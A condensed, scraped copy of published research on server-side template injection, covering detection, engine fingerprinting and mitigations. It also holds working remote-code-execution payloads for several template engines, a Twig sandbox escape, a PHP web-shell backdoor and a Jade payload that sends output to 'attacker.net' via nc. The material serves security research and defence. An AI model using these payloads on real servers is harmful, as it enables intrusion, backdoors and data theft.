---
title: "Server-Side Template Injection (foundational research + Black Hat US-15 whitepaper)"
author: James Kettle (PortSwigger Research)
url: https://portswigger.net/research/server-side-template-injection
date_published: 2015-08-05 (updated 2025-09-03)
date_scraped: 2026-11-28
platform: portswigger
disclosed_report: none
bounty: not stated
vuln_class: ssti
---

<!-- Raw scraped text below. Public reference. The spine of the skill (covers candidate #01 and #02 - the research page IS the BH whitepaper content). -->

# Server-Side Template Injection (James Kettle)

Unsafely embedding user input in templates enables SSTI, a frequently critical vuln extremely easy to mistake for XSS or miss entirely. Unlike XSS, template injection can directly attack web servers' internals and often obtain RCE, turning every vulnerable app into a pivot point.

Arises both through developer error AND intentional exposure of templates for rich functionality (wikis, blogs, marketing apps, CMSes). Intentional template injection is so common that many engines offer a 'sandboxed' mode. This paper: methodology for detecting/exploiting + RCE zerodays for two enterprise apps + generic exploits for five popular engines including sandbox escapes.

## Core example (Twig marketing app)
Safe: `$twig->render("Dear {first_name},", array("first_name" => $user.first_name))` (name passed IN as a value).
Vulnerable: `$twig->render($_GET['custom_email'], array(...))` (user controls the template SOURCE itself).
- `custom_email={{7*7}}` -> `49`
- `custom_email={{self}}` -> `Object of class __TwigTemplate_... could not be converted to string`
This is server-side code execution inside a sandbox; depending on engine, may escape sandbox to arbitrary code.

Key insight: the XSS is just a SYMPTOM of a subtler, more serious vuln. Unintentional SSTI (input concatenated directly into a template) is like SQLi in a poorly-written prepared statement; it's extremely easy to miss as there typically are NO visible cues. Input can come from out-of-band sources (LFI variant: code in log files, session files, /proc/self/environ).

"Server-Side" distinguishes from client-side templating (jQuery, KnockoutJS) = CSTI, abused for XSS.

## METHODOLOGY: Detect -> Identify -> Exploit (Read/Explore/Attack)

### Detect - two contexts, each needs its own method:
**1. Plaintext context** - freeform text where you input HTML directly:
- `smarty=Hello {user.name}` -> `Hello user1`
- `freemarker=Hello ${username}` -> `Hello newuser`
Frequently results in XSS, so XSS presence is a CUE for deeper SSTI probes. Template syntax is chosen not to clash with HTML chars, so manual blackbox assessment easily misses SSTI. To detect, invoke the engine with a statement. Many languages share basic syntax, so generic template-agnostic math payloads detect multiple engines in one request:
- `Hello ${7*7}` -> `Hello 49`

**2. Code context** - user input placed within a template statement, typically a variable name:
- `personal_greeting=username` -> `Hello user01`
Even easier to miss (no obvious XSS, looks like a hashmap lookup). Changing from `username` gives blank or an error. Detect robustly: verify no direct XSS, then break out of the statement and inject an HTML tag after:
- `personal_greeting=username<tag>` -> `Hello` (no reflection)
- `personal_greeting=username}}<tag>` -> `Hello user01 <tag>` (breakout confirmed)

### Identify
After detecting, identify the engine. Sometimes trivial: invalid syntax makes engines identify themselves in error messages. Fails when errors suppressed / not automation-friendly. Burp uses a decision tree of language-specific payloads. A single payload can have multiple distinct success responses: `{{7*'7'}}` -> `49` in Twig, `7777777` in Jinja2, neither if no template language.

### Exploit
**Read** - read the engine documentation first (one zeroday came purely from doc perusal). Key areas:
- 'For Template Authors' basic syntax
- 'Security Considerations' (the dev probably didn't read it; useful hints)
- Lists of builtin methods, functions, filters, variables
- Lists of extensions/plugins (some enabled by default)

**Explore** - explore the environment to find what you have access to: default engine objects + app-specific developer-supplied objects. Many systems expose a 'self'/namespace object with everything in scope + an idiomatic way to list an object's attributes/methods. No self object -> bruteforce variable names (Kettle's SecLists burp-parameter-names.txt wordlist). Developer-supplied objects are especially likely to hold sensitive info and vary per template.

**Attack** - traditional security-audit techniques: review each function for exploitable behavior, in the context of the wider app. Examples trigger arbitrary object creation, file read/write, remote file include, info disclosure, privesc.

## Engine-specific generic exploits

**Unsandboxed Smarty (PHP):** 30 seconds of docs -> RCE: `` {php}echo `id`;{/php} ``

**Mako (Python):**
```
<%
import os
x=os.popen('id').read()
%>
${x}
```

**FreeMarker (Java):** The `?new()` builtin creates arbitrary Java objects. The `Execute` TemplateModel class runs commands:
`<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }` -> `uid=119(tomcat7)...`

**Velocity (Java):** trickier. Bruteforce variable names -> `$class` (ClassTool, Java reflection). Chain `$class.inspect(class/object/string)` + `$class.type` to get references to arbitrary objects, then `Runtime.exec()`:
- Time-based proof: `$class.inspect("java.lang.Runtime").type.getRuntime().exec("sleep 5").waitFor()`
- Full output (Java verbosity):
```
#set($str=$class.inspect("java.lang.String").type)
#set($chr=$class.inspect("java.lang.Character").type)
#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("whoami"))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])
$str.valueOf($chr.toChars($out.read()))
#end
```

**Smarty (secure mode):** whitelists safe PHP funcs (no direct system()), but doesn't prevent invoking methods on classes you can reference. `$smarty` builtin exposes env vars incl. `$SCRIPT_NAME`. `self` object = reference to current template. `self::getStreamVariable("file:///proc/self/loginuid")` reads any file server can read+write. Can call arbitrary static methods: `Smarty_Internal_Write_File::writeFile(...)` creates/overwrites files (needs a Smarty-typed 3rd arg -> use `self::clearConfig()` which returns a Smarty instance). Final backdoor:
`{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}`

**Twig (unsandboxed):** can't call static methods, func returns cast to strings. `_self` documented. `_self.env` = Twig_Environment. `setCache()` -> RFI (blocked by modern PHP allow_url_include). Better: `getFilter()` calls `call_user_func`. Register exec as an undefined-filter callback then invoke:
`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}` -> `uid=1000(k)...`

**Twig (sandboxed):** disables attribute retrieval + whitelists funcs/methods. BUT source `checkMethodAllowed` returns true for objects implementing `Twig_TemplateInterface` (includes `_self`). `_self.displayBlock` is a gadget: `$template->$block($context, $blocks)` call bypasses the whitelist to call any method on any referenceable object:
`{{_self.displayBlock("id",[],{"id":[userObject,"vulnerableMethod"]})}}` - invoke methods on developer-passed objects (iterate `_context` attributes).

**Jade/Pug (Node.js):** blackbox on CodePen:
- `= 7*7` -> `49`
- `= root` -> `[object global]`
- list props: `- var x = root` / `- for(var prop in x)` / `, #{prop}`
- Explore `root.process` -> `root.process.mainModule`
- Bypass word-blocklist by splitting across lines (`- var x = root.process` then `- x = x.mainModule`)
- Exploit: `- var x = root.process` / `- x = x.mainModule.require` / `- x = x('child_process')` / `= x.exec('id | nc attacker.net 80')`

## Case studies
**Alfresco CMS:** low-priv user chains stored XSS in comments + FreeMarker SSTI to get a shell. Can't edit templates directly, so stored XSS forces an admin to install the FreeMarker backdoor (`<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex(url.getArgs())}`) via CSRF to the formprocessor. SELinux disabled by the installer.

**XWiki Enterprise:** anonymous users register + edit wiki pages containing Velocity. Generic `$class` payload unavailable. XWiki supports unsandboxed Groovy/Python but only for users with programming rights -> turns privesc INTO RCE. `$doc` has `save` (saves as current VIEWER) vs `saveAsAuthor`. A low-priv page silently modifies + saves itself with the rights of a passing admin (programming rights), injecting a `{{python}}` backdoor running `check_output`. Other useful: `$xwiki.getURLContent("http://internal-server.net")` (SSRF), `$request.getCookie("password").getValue()`, `$services.csrf.getToken()`.

## Mitigations
- Use a trivial logic-less engine (Mustache, Python's Template).
- MediaWiki runs user code in a sandboxed Lua env with dangerous modules removed.
- Concede RCE is inevitable and sandbox in a locked-down Docker container (capability-dropping, read-only FS, kernel hardening).
- Regexes are NOT effective defense; parser-level sandboxes are error-prone / immature, defense-in-depth only.

## Conclusion
SSTI is only apparent to auditors who explicitly look for it, may appear low-severity until the engine's security posture is assessed. Template engines are server-side sandboxes; allowing untrusted template editing introduces serious risks. When SSTI occurs (intentional or not) it's frequently critical, exposing the web app, the webserver, and adjacent network services.

2020 update: free interactive labs released (Web Security Academy).
